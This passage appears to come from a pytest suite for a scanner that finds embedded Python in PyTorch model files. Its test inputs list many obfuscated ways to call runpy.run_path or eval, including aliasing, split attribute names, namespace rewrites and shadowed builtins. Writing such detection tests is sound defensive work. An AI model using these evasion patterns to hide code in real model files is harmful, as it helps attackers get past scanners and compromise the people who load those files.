                    b"if True: from builtins import dict as real_dict\n"
                    b"original = rp.run_path\nrp.run_path = print\nreal_dict.pop(rp.__dict__, 'run_path')\n",
                    b"if True:\n    from builtins import dict as real_dict\n"
                    b"original = rp.run_path\nrp.run_path = print\nreal_dict.pop(rp.__dict__, 'run_path')\n",
                    b"enabled = True\nif enabled:\n    from builtins import dict as real_dict\n"
                    b"original = rp.run_path\nrp.run_path = print\nreal_dict.pop(rp.__dict__, 'run_path')\n",
                )
            ],
            *[
                (
                    b"original = rp.run_path\nrp.run_path = print\n",
                    import_state
                    + b"real_dict.pop(rp.__dict__, 'run_path')\nrp.__dict__.setdefault('run_path', original)\n",
                    True,
                )
                for import_state in (
                    b"from builtins import (\n    dict as real_dict,\n    len as spare,\n)\n",
                    *_REAL_DICT_IMPORTS,
                )
            ],
            (
                b"original = rp.run_path\nrp.run_path = print\nremove = dict.pop\nrelay = remove\n"
                b"relay(rp.__dict__, 'run_path')\n",
                b"rp.__dict__.setdefault('run_path', original)\n",
                True,
            ),
        ],
    )
    def test_scan_model_preserves_latest_late_runpy_member_state(
        self, detector: JITScriptDetector, prefix_state: bytes, late_state: bytes, expect_finding: bool
    ) -> None:
        padding = _priority_snippet_padding()
        source = (
            b"\x00\xffimport runpy as rp\n"
            + prefix_state
            + padding
            + late_state
            + b"((rp).run_path)('payload.py')\n"
            + padding
        )

        findings = detector.scan_model(source, "pytorch", "payload.bin")
        has_dynamic_finding = any(
            f.type == "code_execution_pattern" and f.pattern == "Dynamic module execution detected" for f in findings
        )

        assert has_dynamic_finding is expect_finding

    @pytest.mark.parametrize(
        ("late_state", "call_line"),
        [
            (b"mod = rp\nmod.run_path = original\n", b"((mod).run_path)('payload.py')\n"),
            (b"mod = rp\nmod.run_path = original\n", b"((rp).run_path)('payload.py')\n"),
            (b"\x00\xffrp.run_path = original\n\x00\xff", b"((rp).run_path)('payload.py')\n"),
            (b"\x00\xffrp.run_path = original\n", b"\x00\xff(\n rp.run_path\n)('payload.py')\n"),
            (b"\x00\xffrp.run_path = original\n", b"\x00\xffrp \\\n .run_path('payload.py')\n"),
            (
                b"\x00\xffrp.run_path = original\n",
                b"\x00\xffgetattr \\\n (rp, 'run_path')('payload.py')\n",
            ),
            (
                b"\x00\xffrp.run_path = original\n",
                b"\x00\xffgetattr(rp, 'run_path')('payload.py')\n",
            ),
            (
                b"\x00\xffrp.run_path = original\n",
                b"\x00\xffgetattr(rp, 'run_' + 'path')('payload.py')\n",
            ),
            (
                b"\x00\xffrp.run_path = original\n",
                b"\x00\xffgetattr \\\n (rp, 'run_' + 'path')('payload.py')\n",
            ),
            (
                b"\x00\xffrp.run_path = original\n",
                b"\x00\xffgetattr(\n rp, 'run_' + 'path'\n)('payload.py')\n",
            ),
            *[
                (mutation, b"((rp).run_path)('payload.py')\n")
                for mutation in (
                    b"\x00\xffrp.__dict__['run_path'] = original\n",
                    b"\x00\xffvars(rp).update(run_path=original)\n",
                    b"\x00\xffrp.__dict__.update({'other': print, 'run_path': original})\n",
                    b"\x00\xffvars(rp).update(other=print, run_path=original)\n",
                    b"\x00\xffrp.__dict__.update(**{'run_path': original})\n",
                    b"\x00\xffrp.__dict__.update({'other': {'x': print}, 'run_path': original})\n",
                    b"restore = rp.__dict__.update\n\x00\xffrestore(run_path=original)\n",
                    b"\x00\xffdict.update(rp.__dict__, run_path=original)\n",
                    b"\x00\xffrestore = dict.update\nrestore(rp.__dict__, run_path=original)\n",
                    b"import builtins\n\x00\xffrestore = builtins.dict.update\n"
                    b"restore(rp.__dict__, run_path=original)\n",
                    b"ns = rp.__dict__\n\x00\xffns.update(run_path=original)\n",
                    b"restore = vars(rp).update\n\x00\xffrestore(run_path=original)\n",
                    b"\x00\xffns = rp.__dict__\nns.update(run_path=original)\n",
                    b"\x00\xffrestore = vars(rp).update\nrestore(run_path=original)\n",
                    b"mod = rp\nns = mod.__dict__\nns.update(run_path=original)\n",
                    b"mod = rp\nrestore = vars(mod).update\nrestore(run_path=original)\n",
                    b"mod = rp\nmapping = mod.__dict__\nrestore = mapping.update\nrestore(run_path=original)\n",
                    b"mod = rp\nmapping = mod.__dict__\nsecond = mapping\nrestore = second.update\n"
                    b"restore(run_path=original)\n",
                    b"mod = rp\nmapping = mod.__dict__\nrestore = mapping.update\napply = restore\n"
                    b"apply(run_path=original)\n",
                    b"\x00\xffrp.__dict__['run_' + 'path'] = original\n",
                    b"\x00\xffrp.__dict__['run' + '_path'] = original\n",
                    b"\x00\xffrp.__dict__[\n    'run' + '_path'\n] = original\n",
                    b"\x00\xffrp.__dict__.update(\n    **{'run' + '_path': original}\n)\n",
                    b"\x00\xffrp.__dict__.__setitem__('run_' + 'path', original)\n",
                    b"if globals().get('enabled'):\n    rp.run_path = original\n",
                    b"if globals().get('enabled'):\n    restore = dict.update\n"
                    b"restore(rp.__dict__, run_path=original)\n",
                    b"class Restore:\n    rp.run_path = original\n",
                    b"restore = (\n    dict.update\n)\nrestore(rp.__dict__, run_path=original)\n",
                    b"import builtins\nrestore = getattr(builtins, 'dict').update\n"
                    b"restore(rp.__dict__, run_path=original)\n",
                    b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                    b"        pass\nreal = builtins.dict\nbuiltins.dict = Safe\nmapping = builtins.__dict__\n"
                    b"restore = mapping.update\nrestore(dict=real)\n"
                    b"builtins.dict.update(rp.__dict__, run_path=original)\n",
                    b"import builtins\nnamespace_of = builtins.vars\nbuiltins.vars = lambda obj: {}\n"
                    b"namespace_of(rp).update(run_path=original)\n",
                    b"import builtins\nnamespace_of = builtins.vars\nbuiltins.vars = lambda obj: {}\n"
                    b"mapping = namespace_of(rp)\nrestore = mapping.update\nrestore(run_path=original)\n",
                    b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                    b"        pass\nreal = builtins.dict\nbuiltins.dict = Safe\n"
                    b"if globals().get('enabled'):\n    mapping = builtins.__dict__\n"
                    b"mapping.update(dict=real)\nbuiltins.dict.update(rp.__dict__, run_path=original)\n",
                    b"class Restore:\n    restore = dict.update\n    restore(rp.__dict__, run_path=original)\n",
                    b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                    b"        pass\nreal = builtins.dict\nbuiltins.dict = Safe\nmapping = builtins.__dict__\n"
                    b"restore = mapping.update\nif globals().get('enabled'):\n    restore = Safe.update\n"
                    b"restore(dict=real)\nbuiltins.dict.update(rp.__dict__, run_path=original)\n",
                )
            ],
            (
                b"harmless = None\nfield: setattr(rp, 'run_path', original) = harmless\n",
                b"rp.run_path('payload.py')\n",
            ),
        ],
    )
    def test_scan_model_detects_possible_late_runpy_member_restore(self, late_state: bytes, call_line: bytes) -> None:
        source = _padded_source(
            b"\x00\xffimport runpy as rp\noriginal = rp.run_path\nrp.run_path = print\n", late_state + call_line
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    @pytest.mark.parametrize(
        ("prefix_state", "tail_state"),
        [
            (
                b"import builtins\nread_member = builtins.getattr\nbuiltins.getattr = lambda *args: print\n",
                b"read_member(rp, 'run_path')('payload.py')\n",
            ),
            (
                b"import builtins\nread_member = builtins.getattr\nbuiltins.getattr = lambda *args: print\n",
                b"read_member \\\n (rp, 'run_path')('payload.py')\n",
            ),
            (
                b"original = rp.run_path\nrp.run_path = print\nimport builtins\n"
                b"namespace_of = builtins.vars\nbuiltins.vars = lambda obj: {}\n",
                b"namespace_of(rp).update(run_path=original)\n((rp).run_path)('payload.py')\n",
            ),
        ],
    )
    def test_scan_model_detects_saved_builtin_helper_runpy_action_across_padding(
        self, prefix_state: bytes, tail_state: bytes
    ) -> None:
        source = _padded_source(b"\x00\xffimport runpy as rp\n" + prefix_state, tail_state)

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_detects_deep_folded_framed_runpy_getattr_without_recursion(self) -> None:
        member_expression = b" + ".join([b"'run_'", *([b"''"] * 1_000), b"'path'"])
        source = _padded_source(
            b"\x00\xffimport runpy as rp\n", b"\x00\xffgetattr(rp, " + member_expression + b")('payload.py')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    @pytest.mark.parametrize("frame", [b"", b"\x00\xff"])
    def test_scan_model_detects_late_runpy_call_after_unreachable_member_overwrite(self, frame: bytes) -> None:
        source = _padded_source(
            b"\x00\xffimport runpy as rp\n",
            frame + b"if False:\n    rp.__dict__.update(run_path=print)\n" + b"rp.run_path('payload.py')\n",
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    @pytest.mark.parametrize(
        "shadow_state",
        [
            b"class Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n        pass\n"
            + b"dict = Safe\ndict.update(rp.__dict__, run_path=print)\n",
            b"import builtins as bi\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
            + b"        pass\nbi.dict = Safe\nbuiltins.dict.update(rp.__dict__, run_path=print)\n",
        ],
    )
    def test_scan_model_ignores_shadowed_dict_update_before_dangerous_runpy_call(self, shadow_state: bytes) -> None:
        source = _padded_source(b"\x00\xffimport runpy as rp\n", shadow_state + b"((rp).run_path)('payload.py')\n")

        assert "Dynamic module execution detected" in _execution_patterns(source)

    @pytest.mark.parametrize(
        "call_line",
        [b"getattr(rp, 'run_path')('safe')\n", b"getattr(\n    rp, 'run_path'\n)('safe')\n"],
    )
    def test_scan_model_ignores_shadowed_getattr_execution_endpoint(self, call_line: bytes) -> None:
        source = _padded_source(b"\x00\xffimport runpy as rp\n", b"getattr = lambda obj, name: print\n" + call_line)

        assert "Dynamic module execution detected" not in _execution_patterns(source)

    def test_scan_model_handles_distinct_builtins_alias_noise_before_safe_runpy_call(self) -> None:
        aliases = b"".join(f"bi_{index} = builtins\n".encode() for index in range(4_000))
        noise = b"    # noise\n" * 1_000
        source = _padded_source(
            b"\x00\xffimport runpy as rp\nimport builtins\n",
            aliases + noise + b"rp.run_path = print\nrp.run_path('safe')\n",
        )

        assert "Dynamic module execution detected" not in _execution_patterns(source)

    def test_scan_model_handles_distinct_builtins_alias_helper_write_noise_before_safe_runpy_call(self) -> None:
        aliases = b"".join(f"bi_{index} = builtins\n".encode() for index in range(2_000))
        writes = b"".join(f"bi_0.setattr = lambda *args: None  # write {index}\n".encode() for index in range(2_000))
        source = _padded_source(
            b"\x00\xffimport runpy as rp\nimport builtins\n",
            aliases + writes + b"rp.run_path = print\nrp.run_path('safe')\n",
        )

        assert "Dynamic module execution detected" not in _execution_patterns(source)

    @pytest.mark.parametrize("identifier_count", [25, 50, 100])
    def test_canonical_builtin_helper_lookup_scales_with_current_identifiers(self, identifier_count: int) -> None:
        identifiers = {f"helper_{index}" for index in range(identifier_count)}
        aliases = _CountingAliasMapping(
            {
                **dict.fromkeys(identifiers, "vars"),
                **{f"unrelated_{index}": "getattr" for index in range(identifier_count * 8)},
            }
        )

        matched = jit_script_module._canonical_builtin_helper_aliases_in(
            identifiers,
            aliases,
            {"vars"},
        )

        assert matched == identifiers
        assert aliases.lookups == identifier_count
        assert aliases.iterations == 0

    @pytest.mark.parametrize("alias_count", [25, 50, 100])
    def test_multiline_builtins_alias_continuation_lookup_is_linear(
        self, alias_count: int, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        original_line_check = jit_script_module._line_starts_continued_priority_getattr
        calls = 0
        lookups = 0
        iterations = 0
        alias_map_sizes: list[int] = []

        def counted_line_check(
            code_line: bytes,
            canonical_builtin_helper_aliases: Mapping[str, str] | None = None,
            shadowed_builtin_helper_names: set[str] | None = None,
        ) -> bool:
            nonlocal calls, lookups, iterations
            calls += 1
            alias_map_sizes.append(len(canonical_builtin_helper_aliases or {}))
            counted_aliases = _CountingAliasMapping(canonical_builtin_helper_aliases or {})
            result = original_line_check(code_line, counted_aliases, shadowed_builtin_helper_names)
            lookups += counted_aliases.lookups
            iterations += counted_aliases.iterations
            return result

        monkeypatch.setattr(
            jit_script_module,
            "_line_starts_continued_priority_getattr",
            counted_line_check,
        )
        candidate = b"".join(f"bi_{index} = (\n    builtins\n)\n".encode() for index in range(alias_count))

        usage_lines, proved_rule_codes = jit_script_module._priority_alias_usage_lines(
            candidate,
            frozenset({b"rp"}),
            0,
        )

        assert usage_lines == []
        assert proved_rule_codes == frozenset()
        assert calls == 3 * alias_count
        assert lookups == 2 * alias_count
        assert iterations == 0
        assert alias_map_sizes[-1] == 4 * alias_count + 8

    @pytest.mark.parametrize(
        ("helper_transition", "endpoint", "expect_dynamic_finding"),
        [
            pytest.param(
                b"",
                b"read_member(\n    rp,\n    'run_path'\n)('payload.py')\n",
                True,
                id="malicious",
            ),
            pytest.param(
                b"read_member = len\n",
                b"read_member(\n    []\n)\n",
                False,
                id="safe-rebound",
            ),
        ],
    )
    def test_scan_model_preserves_multiline_getattr_alias_state_after_alias_noise(
        self, helper_transition: bytes, endpoint: bytes, expect_dynamic_finding: bool
    ) -> None:
        padding = _priority_snippet_padding()
        aliases = b"".join(f"bi_{index} = (\n    builtins\n)\n".encode() for index in range(16))
        source = (
            b"\x00\xffimport runpy as rp\nimport builtins\nread_member = builtins.getattr\n"
            + aliases
            + padding
            + helper_transition
            + endpoint
            + padding
        )

        findings = JITScriptDetector().scan_model(source, "pytorch", "payload.bin")
        has_dynamic_finding = any(
            finding.type == "code_execution_pattern" and finding.pattern == "Dynamic module execution detected"
            for finding in findings
        )

        assert has_dynamic_finding is expect_dynamic_finding
        if not expect_dynamic_finding:
            assert not any(finding.type == "analysis_incomplete" for finding in findings)

    def test_scan_model_detects_multiline_unicode_getattr_alias_after_alias_noise(self) -> None:
        aliases = b"".join(f"bi_{index} = (\n    builtins\n)\n".encode() for index in range(16))
        source = _padded_source(
            b"\x00\xffimport runpy as rp\n" + "from builtins import getattr as réad\n".encode() + aliases,
            "réad(\n    rp,\n    'run_path'\n)('payload.py')\n".encode(),
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_detects_tail_runpy_call_after_builtins_alias_helper_noise(self) -> None:
        padding = _priority_snippet_padding()
        aliases = b"".join(f"bi_{index} = builtins\n".encode() for index in range(64))
        helper_writes = b"bi_0.setattr = lambda *args: None\n" * 64
        source = (
            b"\x00\xffimport runpy as rp\nimport builtins\n"
            + aliases
            + helper_writes
            + padding
            + b"\x00\xff((rp).run_path)('payload.py')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_keeps_safe_runpy_call_clean_after_builtins_alias_helper_noise(self) -> None:
        aliases = b"".join(f"bi_{index} = builtins\n".encode() for index in range(64))
        helper_writes = b"bi_0.setattr = lambda *args: None\n" * 64
        source = (
            b"import runpy as rp\nimport builtins\n"
            + aliases
            + helper_writes
            + b"rp.run_path = print\nrp.run_path('safe')\n"
        )

        findings = JITScriptDetector().scan_model(source, "pytorch", "payload.bin")

        assert not any(finding.type in {"code_execution_pattern", "analysis_incomplete"} for finding in findings)

    def test_scan_model_detects_tail_framed_runpy_member_restore_with_prefix_context(
        self, window_padding: bytes
    ) -> None:
        source = (
            b"\x00\xffimport runpy as rp\noriginal = rp.run_path\nrp.run_path = print\n"
            + window_padding * 2
            + b"\x00\xffrp.run_path = original\n\x00\xff((rp).run_path)('payload.py')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_detects_late_wildcard_import_call_after_priority_window(self) -> None:
        leading_blocks = _benign_snippet_preamble()
        padding = _priority_snippet_padding()
        source = b"\x00\xff" + leading_blocks + b"from runpy import *\n" + padding + b"run_path('payload.py')\n"

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_preserves_raw_runpy_hit_in_compacted_priority_gap(self) -> None:
        leading_blocks = _benign_snippet_preamble()
        source = _padded_source(b"\x00\xff" + leading_blocks + b"import os\n", b"runpy.run_path('payload.py')\n")

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_scan_model_detects_later_priority_alias_pair_inside_same_block(self) -> None:
        leading_blocks = _benign_snippet_preamble()
        padding = _priority_snippet_padding(b"    # pad\n")
        source = (
            b"\x00\xff" + leading_blocks + b"def payload():\n"
            b"    import os\n"
            + padding
            + b"    import runpy as rp\n"
            + padding
            + b"    return rp.run_path('payload.py')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(source)

    def test_embedded_python_prefix_context_tail_starts_are_bounded(self, window_padding: bytes) -> None:
        prefix = b"\x00\xffimport runpy as rp\n" + b"# prefix\n" * 1024
        tail_blocks = b"".join(
            f'def harmless_{index}():\n    """rp.run_path(\'payload.py\')"""\n    return {index}\n'.encode()
            for index in range(128)
        )
        data = prefix + window_padding + tail_blocks

        windows = jit_script_module._embedded_python_extraction_windows(data)

        assert len(windows) <= 3 + (2 * jit_script_module._MAX_DEFAULT_EMBEDDED_PYTHON_SNIPPETS)

    def test_single_window_prefix_context_checks_are_bounded(self, monkeypatch: pytest.MonkeyPatch) -> None:
        original_is_priority_context = jit_script_module._is_priority_prefix_context_statement
        priority_context_checks = 0

        def recording_is_priority_context(
            context: bytes,
            statement: bytes,
            active_priority_names: set[str],
        ) -> bool:
            nonlocal priority_context_checks
            priority_context_checks += 1
            return original_is_priority_context(context, statement, active_priority_names)

        monkeypatch.setattr(
            jit_script_module,
            "_is_priority_prefix_context_statement",
            recording_is_priority_context,
        )
        data = b"\x00\xffsink = eval\n" + b"".join(
            f"def benign_{index}():\n    return {index}\n}}\x00".encode() for index in range(128)
        )

        windows = jit_script_module._embedded_python_extraction_windows(data)

        assert windows
        assert priority_context_checks <= 1

    def test_contextual_priority_windows_skip_binary_without_priority_import(
        self,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        def unexpected_structural_scan(_line: bytes) -> bytes:
            raise AssertionError("binary lines should not be structurally scanned without a priority import")

        monkeypatch.setattr(jit_script_module, "_python_structural_line_bytes", unexpected_structural_scan)
        data = b"header\n\x00" + (b"benign binary payload\n" * 4096)

        assert jit_script_module._contextual_priority_framed_windows(data) == []

    @pytest.mark.parametrize(("name", "dangerous"), [("runner8", True), ("runner80", False)])
    def test_framed_call_matches_the_complete_import_alias(
        self, detector: JITScriptDetector, name: str, dangerous: bool
    ) -> None:
        # More than eight retained imports triggers the identifier filter for each fragment.
        imports = b"".join(f"from runpy import run_path as runner{i}\n".encode() for i in range(9))
        source = imports + b"\xff" + f"{name}('payload.py')\n".encode()
        findings = detector.scan_model(source, "pytorch", "payload.bin")
        assert any(f.pattern == "Dynamic module execution detected" for f in findings) is dangerous

    def test_source_like_start_rejects_binary_assignment_opcode(self) -> None:
        binary_payload = b"\x80\x04K=\x94M:\x01M;\x01M<\x01M=\x01"

        assert jit_script_module._has_source_like_embedded_python_start(binary_payload) is False
        assert jit_script_module._has_source_like_embedded_python_start(b"\x00sink = eval\nsink('1+1')\n") is True

    def test_scan_model_does_not_flag_builtin_substring_inside_identifier(self, detector: JITScriptDetector) -> None:
        data = b"\x00\xffdef benign_weight_marker():\n    opened = 1\n    file_count = opened\n    return file_count\n"

        findings = detector.scan_model(data, "pytorch", "payload.bin")

        assert not any(finding.type == "dangerous_builtin" for finding in findings)
        assert not any(finding.severity == "CRITICAL" for finding in findings)

    def test_scan_model_detects_alias_to_dangerous_builtin(self, detector: JITScriptDetector) -> None:
        data = b"\x00\xffdef payload(value):\n    sink = eval\n    return sink(value)\n"

        findings = detector.scan_model(data, "pytorch", "payload.bin")

        assert any(finding.type == "dangerous_builtin" and finding.builtin == "eval" for finding in findings)

    def test_scan_model_detects_alias_to_builtins_module(self, detector: JITScriptDetector) -> None:
        data = b"\x00\xffdef payload(value):\n    import builtins as b\n    module = b\n    return module.eval(value)\n"

        findings = detector.scan_model(data, "pytorch", "payload.bin")

        assert any(finding.type == "dangerous_builtin" and finding.builtin == "eval" for finding in findings)

    @pytest.mark.parametrize(
        "body",
        [
            "return __builtins__.eval(value)",
            "return __builtin__.eval(value)",
            "return __builtins__['eval'](value)",
            "return __builtin__.__dict__['eval'](value)",
            "return getattr(__builtins__, 'eval')(value)",
            "return __builtins__.get('eval')(value)",
            "return __builtins__.__getitem__('eval')(value)",
            "return __builtins__['ev' + 'al'](value)",
            "return globals()['__builtins__']['eval'](value)",
            "return globals().get('__builtins__').eval(value)",
            "return eval.__call__(value)",
            "sink = eval.__call__\n    return sink(value)",
            "return getattr(eval, '__call__')(value)",
            "return __builtins__.eval.__call__(value)",
            "return __builtins__.__getattribute__('eval')(value)",
            "module = __builtins__\n    return module.eval(value)",
            "module = __builtins__ if value else object()\n    return module.eval(value)",
            "import __builtin__ as module\n    return module.eval(value)",
            "namespace = __builtins__.__dict__\n    return namespace['eval'](value)",
            "namespace = vars(__builtins__)\n    return namespace.get('eval')(value)",
        ],
    )
    def test_scan_model_detects_dangerous_dunder_builtins_access(self, body: str) -> None:
        _assert_eval_body_detected(body)

    @pytest.mark.parametrize(
        "body",
        [
            "callbacks = [eval]\n    return callbacks[0](value)",
            "callbacks = {'run': eval}\n    return callbacks['run'](value)",
            "callbacks = {'run': eval}\n    return callbacks.get('run')(value)",
            "callbacks = [len, eval]\n    alias = callbacks\n    return alias[1](value)",
            "callbacks = [[eval]]\n    return callbacks[0][0](value)",
            "callbacks = [len, eval]\n    return callbacks[-1](value)",
            "callbacks = [len]\n    callbacks[-1] = eval\n    return callbacks[0](value)",
            "callbacks = [len]\n    callbacks[0] = eval\n    return callbacks[-1](value)",
            "callbacks = [len]\n    alias = callbacks\n    alias[0] = eval\n    return callbacks[0](value)",
            "callbacks = alias = [len]\n    alias[0] = eval\n    return callbacks[0](value)",
            "callbacks = [eval]\n    independent = [eval]\n    callbacks[0] = len\n    return independent[0](value)",
            "callbacks = [eval] if value else {0: len}\n    return callbacks[0](value)",
            "callbacks = [len] if value else {0: eval}\n    return callbacks[0](value)",
            "return object.__getattribute__(__builtins__, 'eval')(value)",
            "holder.sink = eval\n    return holder.sink(value)",
            "setattr(holder, 'sink', eval)\n    return holder.sink(value)",
            "object.__setattr__(holder, 'sink', eval)\n    return holder.sink(value)",
        ],
    )
    def test_scan_model_detects_dangerous_builtins_through_indirect_storage(self, body: str) -> None:
        detector = JITScriptDetector()
        data = f"\x00\xffdef payload(value, holder):\n    {body}\n".encode()

        findings = detector.scan_model(data, "pytorch", "payload.bin")

        assert any(finding.type == "dangerous_builtin" and finding.builtin == "eval" for finding in findings)

    @pytest.mark.parametrize(
        "data",
        [
            b"\x00\xffclass H:\n    sink = eval\nH().sink('1+1')\n",
            b"\x00\xffclass H:\n    sink = eval\nholder = H()\nholder.sink('1+1')\n",
            (b"\x00\xffdef payload(holder):\n    holder.__dict__['sink'] = eval\n    return holder.sink('1+1')\n"),
            (b"\x00\xffdef payload(holder):\n    vars(holder)['sink'] = eval\n    return holder.sink('1+1')\n"),
            (b"\x00\xffdef framing():\n    return None\nglobals()['sink'] = eval\nsink('1+1')\n"),
            (b"\x00\xffsink = None\ndef configure():\n    global sink\n    sink = eval\nconfigure()\nsink('1+1')\n"),
            (
                b"\x00\xffdef outer():\n"
                b"    sink = None\n"
                b"    def configure():\n"
                b"        nonlocal sink\n"
                b"        sink = eval\n"
                b"    configure()\n"
                b"    return sink('1+1')\n"
                b"outer()\n"
            ),
            (
                b"\x00\xffdef payload():\n"
                b"    match {'run': eval}:\n"
                b"        case {'run': sink}:\n"
                b"            return sink('1+1')\n"
            ),
            (
                b"\x00\xffdef payload():\n"
                b"    callbacks = {'run': eval}\n"
                b"    match callbacks:\n"
                b"        case {'run': sink}:\n"
                b"            return sink('1+1')\n"
            ),
            (b"\x00\xffeval = lambda value: value\nfrom builtins import *\neval('1+1')\n"),
        ],
    )
    def test_scan_model_detects_dangerous_builtins_across_extended_alias_transfers(self, data: bytes) -> None:
        _assert_eval_builtin_detected(data)

    @pytest.mark.parametrize(
        "data",
        [
            b"\x00\xffclass H:\n    sink = eval\n    sink = len\nH().sink([])\n",
            (b"\x00\xffclass H:\n    sink = eval\nholder = H()\nholder.sink = len\nholder.sink([])\n"),
            (
                b"\x00\xffdef benign(holder):\n"
                b"    holder.__dict__['sink'] = eval\n"
                b"    holder.__dict__['sink'] = len\n"
                b"    return holder.sink([])\n"
            ),
            (
                b"\x00\xffdef benign(holder):\n"
                b"    vars = lambda value: value.storage\n"
                b"    vars(holder)['sink'] = eval\n"
                b"    return holder.sink([])\n"
            ),
            (
                b"\x00\xffdef framing():\n"
                b"    return None\n"
                b"globals = lambda: {}\n"
                b"globals()['sink'] = eval\n"
                b"sink = len\n"
                b"sink([])\n"
            ),
            (b"\x00\xffsink = len\ndef configure():\n    global sink\n    sink = eval\nsink([])\n"),
            (b"\x00\xffsink = eval\ndef configure():\n    global sink\n    sink = len\nconfigure()\nsink([])\n"),
            (
                b"\x00\xffdef benign():\n"
                b"    sink = eval\n"
                b"    def configure():\n"
                b"        nonlocal sink\n"
                b"        sink = len\n"
                b"    configure()\n"
                b"    return sink([])\n"
            ),
            (
                b"\x00\xffdef benign():\n"
                b"    match {'safe': len, 'unused': eval}:\n"
                b"        case {'safe': sink}:\n"
                b"            return sink([])\n"
            ),
            b"\x00\xfffrom helpers import *\ndef benign(eval):\n    return eval('1+1')\n",
        ],
    )
    def test_scan_model_avoids_false_positives_across_extended_alias_transfers(self, data: bytes) -> None:
        _assert_no_critical_builtin_findings(data)

    @pytest.mark.parametrize(
        "data",
        [
            (
                b"\x00\xffsink = None\n"
                b"def configure():\n"
                b"    global sink\n"
                b"    sink = eval\n"
                b"run = configure\n"
                b"run()\n"
                b"sink('1+1')\n"
            ),
            (b"\x00\xffdef get_callback():\n    return eval\nsink = get_callback()\nsink('1+1')\n"),
            b"\x00\xffdef get_callback():\n    return eval\nget_callback()('1+1')\n",
            (
                b"\x00\xffcallbacks = None\n"
                b"def configure():\n"
                b"    global callbacks\n"
                b"    callbacks = [eval]\n"
                b"configure()\n"
                b"callbacks[0]('1+1')\n"
            ),
            (
                b"\x00\xffmodule = None\n"
                b"def configure():\n"
                b"    global module\n"
                b"    module = __builtins__\n"
                b"configure()\n"
                b"module.eval('1+1')\n"
            ),
            b"\x00\xffdef payload():\n    runner = map\n    return list(runner(eval, ['1+1']))\n",
            (b"\x00\xffdef payload(values):\n    order = sorted\n    return order(values, key=eval)\n"),
            b"\x00\xffdef payload():\n    return eval.__getattribute__('__call__')('1+1')\n",
            b"\x00\xffdef payload():\n    return object.__getattribute__(eval, '__call__')('1+1')\n",
            b"\x00\xffdef run(callback):\n    return callback('1+1')\nrun(eval)\n",
            b"\x00\xffclass H:\n    callbacks = [eval]\nH.callbacks[0]('1+1')\n",
            b"\x00\xffclass H:\n    callbacks = [eval]\nH().callbacks[0]('1+1')\n",
            b"\x00\xfflocals()['sink'] = eval\nsink('1+1')\n",
            (b"\x00\xffdef framing():\n    return None\nlocals()['sink'] = eval\nsink('1+1')\n"),
            (b"\x00\xffdef payload(holder):\n    holder.callbacks = [eval]\n    return holder.callbacks[0]('1+1')\n"),
            (b"\x00\xfffrom builtins import getattr as lookup\nlookup(__builtins__, 'eval')('1+1')\n"),
            (b"\x00\xfffrom builtins import map as apply\nlist(apply(eval, ['1+1']))\n"),
            (b"\x00\xffclass H:\n    def __init__(self):\n        self.sink = eval\nH().sink('1+1')\n"),
            (b"\x00\xffclass H:\n    def __init__(self):\n        self.callbacks = [eval]\nH().callbacks[0]('1+1')\n"),
            (b"\x00\xffdef framing():\n    return None\neval = len\ndel eval\neval('1+1')\n"),
            (
                b"\x00\xffdef framing():\n"
                b"    return None\n"
                b"try:\n"
                b"    raise ValueError\n"
                b"except Exception as eval:\n"
                b"    pass\n"
                b"eval('1+1')\n"
            ),
            b"\x00\xffdef run(callback):\n    return callback('1+1')\nrun(*[eval])\n",
            (b"\x00\xffdef run(callback=None):\n    return callback('1+1')\nrun(**{'callback': eval})\n"),
            (b"\x00\xffdef run(callback):\n    return callback('1+1')\nholder.run = run\nholder.run(eval)\n"),
            (b"\x00\xffclass H:\n    def run(self, callback):\n        return callback('1+1')\nH().run(eval)\n"),
            (b"\x00\xffdef payload():\n    run = lambda callback: callback('1+1')\n    return run(eval)\n"),
            (
                b"\x00\xffclass H:\n"
                b"    def __init__(self, callback):\n"
                b"        self.sink = callback\n"
                b"H(eval).sink('1+1')\n"
            ),
            b"\x00\xffclass B:\n    sink = eval\nclass H(B):\n    pass\nH().sink('1+1')\n",
            (b"\x00\xffdef payload():\n    first, *rest = [len, eval]\n    return rest[0]('1+1')\n"),
            (b"\x00\xffdef run(callback):\n    return callback('1+1')\ndef get():\n    return run\nget()(eval)\n"),
            (b"\x00\xffdef run(callback):\n    return callback('1+1')\ncallbacks = [run]\ncallbacks[0](eval)\n"),
            (b"\x00\xffdef run(getter):\n    return getter(__builtins__, 'eval')('1+1')\nrun(getattr)\n"),
            (b"\x00\xffdef framing():\n    return None\ncallbacks = []\ncallbacks.append(eval)\ncallbacks[0]('1+1')\n"),
            (b"\x00\xffdef framing():\n    return None\nglobals()['sink'] = eval\nglobals()['sink']('1+1')\n"),
            (b"\x00\xffclass H:\n    def run(self, callback):\n        return callback('1+1')\nH.run(H(), eval)\n"),
            (b"\x00\xffimport builtins\ngetattr(builtins, '__dict__')['eval']('1+1')\n"),
            (
                b"\x00\xffclass C:\n"
                b"    def __enter__(self):\n"
                b"        return eval\n"
                b"    def __exit__(self, *_args):\n"
                b"        pass\n"
                b"with C() as sink:\n"
                b"    sink('1+1')\n"
            ),
            (
                b"\x00\xffclass C:\n"
                b"    async def __aenter__(self):\n"
                b"        return eval\n"
                b"    async def __aexit__(self, *_args):\n"
                b"        pass\n"
                b"async def payload():\n"
                b"    async with C() as sink:\n"
                b"        sink('1+1')\n"
            ),
            (b"\x00\xffdef deco(function):\n    return eval\n@deco\ndef sink():\n    pass\nsink('1+1')\n"),
